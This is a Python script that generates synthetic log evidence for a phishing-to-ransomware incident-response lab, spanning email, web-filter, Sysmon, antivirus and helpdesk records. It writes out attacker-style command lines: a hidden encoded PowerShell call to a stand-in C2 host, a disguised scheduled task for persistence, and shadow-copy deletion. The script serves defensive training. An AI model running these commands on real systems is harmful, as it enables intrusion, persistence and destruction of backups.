#!/usr/bin/env python3
"""Generate the synthetic evidence for lab 02-08 (phishing to endpoint compromise, case CORP-2026-1214).

Files written to OUTDIR:
  email-gateway.log    gateway verdicts, including a message released by an over-broad allow-list entry
  web-filter.log       URL-filter decisions with categories (uncategorized is allowed - a planted gap)
  sysmon.jsonl         Sysmon-style events from PC-ACC07 (EventID 1 process, 3 network, 11 file create,
                       23 file delete) as JSON lines; the PowerShell payload is a harmless lab command
  av.log               endpoint antivirus log, including detections skipped by an exclusion path
  app-events.jsonl     Windows Application log entries (EventID 1000 application crash) for a vulnerable service
  helpdesk-ticket.txt  a vishing ticket ("IT support" calling with a cloned manager's voice)

Everything is synthetic: .example domains, RFC 1918 / RFC 5737 addresses, no real malware.
"""
from __future__ import annotations

import base64
import json
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

T0 = datetime(2026, 12, 14, 9, 0, 0, tzinfo=timezone.utc)
HOST, USER, IP = "PC-ACC07", r"CORP\noor", "10.20.10.47"
C2 = ("updates-cdn.example", "203.0.113.120")


def ts(sec: float) -> str:
    return (T0 + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")[:-4] + "Z"


def main() -> None:
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    out = Path(sys.argv[1])
    out.mkdir(parents=True, exist_ok=True)

    (out / "email-gateway.log").write_text("\n".join([
        f'{ts(0)} mid=7781 from=<payments@supplier-portal.example> to=<noor@corp.example.com> subject="Remittance advice 12/14" '
        'spf=pass dkim=pass dmarc=pass attachment="Remittance_1214.docm" att_type=application/vnd.ms-word.document.macroEnabled.12 '
        'sandbox=skipped spam_score=6.2 action=deliver reason="sender allow-list: *.example"',
        f'{ts(40)} mid=7782 from=<payments@supplier-portal.example> to=<finance@corp.example.com> subject="Remittance advice 12/14" '
        'spf=pass dkim=pass dmarc=pass attachment="Remittance_1214.docm" sandbox=skipped spam_score=6.2 action=deliver '
        'reason="sender allow-list: *.example"',
    ]) + "\n")

    payload = "Write-Output 'LAB SIMULATION ONLY'; Invoke-WebRequest -Uri http://updates-cdn.example/api/v1/register -UseBasicParsing"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    ev = []

    def proc(sec, pid, image, cmd, ppid, pimage, pcmd=""):
        ev.append({"UtcTime": ts(sec), "EventID": 1, "Computer": HOST, "User": USER, "ProcessId": pid, "Image": image,
                   "CommandLine": cmd, "ParentProcessId": ppid, "ParentImage": pimage, "ParentCommandLine": pcmd})

    def net(sec, pid, image, dst, port, host=""):
        ev.append({"UtcTime": ts(sec), "EventID": 3, "Computer": HOST, "ProcessId": pid, "Image": image, "SourceIp": IP,
                   "DestinationIp": dst, "DestinationPort": port, "DestinationHostname": host, "Protocol": "tcp"})

    def fcreate(sec, pid, image, target):
        ev.append({"UtcTime": ts(sec), "EventID": 11, "Computer": HOST, "ProcessId": pid, "Image": image, "TargetFilename": target})

    word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    outlook = r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"
    ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    upd = r"C:\Users\noor\AppData\Local\Temp\lab-excluded\svc_update.exe"
    proc(300, 4120, word, f'"{word}" /n "C:\\Users\\noor\\Downloads\\Remittance_1214.docm"', 2210, outlook)
    proc(318, 5332, ps, f"powershell.exe -NoP -W Hidden -EncodedCommand {enc}", 4120, word)
    net(319, 5332, ps, C2[1], 80, C2[0])
    fcreate(321, 5332, ps, upd)
    proc(330, 6010, upd, f'"{upd}" --install', 5332, ps)
    proc(331, 6044, r"C:\Windows\System32\schtasks.exe",
         r'schtasks.exe /Create /SC MINUTE /MO 5 /TN "OneDrive Sync Helper" /TR "C:\Users\noor\AppData\Local\Temp\lab-excluded\svc_update.exe"',
         6010, upd)
    for i in range(12):  # beacon every 300 s (+/- small jitter); Sysmon NetworkConnect for the implant
        net(340 + i * 300 + (i % 3) * 4, 6010, upd, C2[1], 443, C2[0])
    proc(3900, 6510, r"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", 6010, upd)
    for i in range(40):  # ransomware-like burst: create .locked copies of share files (names only - synthetic)
        fcreate(3910 + i * 0.5, 6010, upd, f"\\\\FS01\\finance\\2026\\Q4\\ledger_{i:02d}.xlsx.locked")
        ev.append({"UtcTime": ts(3910 + i * 0.5 + 0.1), "EventID": 23, "Computer": HOST, "ProcessId": 6010, "Image": upd,
                   "TargetFilename": f"\\\\FS01\\finance\\2026\\Q4\\ledger_{i:02d}.xlsx"})
    fcreate(3935, 6010, upd, r"\\FS01\finance\2026\Q4\HOW_TO_RECOVER.txt")
    ev.sort(key=lambda e: e["UtcTime"])
    (out / "sysmon.jsonl").write_text("\n".join(json.dumps(e) for e in ev) + "\n")

    (out / "web-filter.log").write_text("\n".join(
        [f"{ts(319)} {IP} noor GET http://updates-cdn.example/api/v1/register category=uncategorized action=allow policy=default"] +
        [f"{ts(340 + i * 300 + (i % 3) * 4)} {IP} noor CONNECT updates-cdn.example:443 category=uncategorized action=allow policy=default"
         for i in range(12)] +
        [f"{ts(600)} 10.20.10.52 sami GET http://games.example.org/ category=games action=block policy=default"]) + "\n")

    (out / "av.log").write_text("\n".join([
        f"{ts(321)} {HOST} scan=realtime file={upd} result=skipped reason=\"path exclusion C:\\Users\\*\\AppData\\Local\\Temp\\lab-excluded\\*\"",
        f"{ts(3900)} {HOST} scan=behaviour process=vssadmin.exe result=alert-only rule=\"Shadow copy deletion\" action=none mode=audit",
        f"{ts(5400)} PC-ACC09 scan=realtime file=C:\\Users\\lee\\Downloads\\eicar.com.txt result=quarantined threat=EICAR-Test-File",
    ]) + "\n")

    (out / "app-events.jsonl").write_text("\n".join(json.dumps(e) for e in [
        {"TimeCreated": ts(7200 + i * 60), "Computer": "SRV-APP02", "EventID": 1000, "Provider": "Application Error",
         "Message": "Faulting application name: labinventory.exe, version 2.1.0.0, Faulting module name: labinventory.exe, "
                    "Exception code: 0xc0000409, Fault offset: 0x0000000000012a4f"} for i in range(5)] +
        [{"TimeCreated": ts(7500), "Computer": "SRV-APP02", "EventID": 7031, "Provider": "Service Control Manager",
          "Message": "The Lab Inventory service terminated unexpectedly. It has done this 5 time(s)."}]) + "\n")

    (out / "helpdesk-ticket.txt").write_text(
        "Ticket HD-50311  2026-12-14 08:40 UTC  caller: 'Rami (IT Service Desk)'  callback number: withheld\n"
        "User noor reports: caller sounded exactly like her manager at first, then 'transferred' her to IT. Asked her to\n"
        "approve an MFA push 'to fix mailbox sync' and to read the 6-digit code shown in the authenticator app.\n"
        "User approved one push and read one code. Caller ended the call when asked for a ticket number.\n")
    print(f"case CORP-2026-1214 written to {out}")


if __name__ == "__main__":
    main()
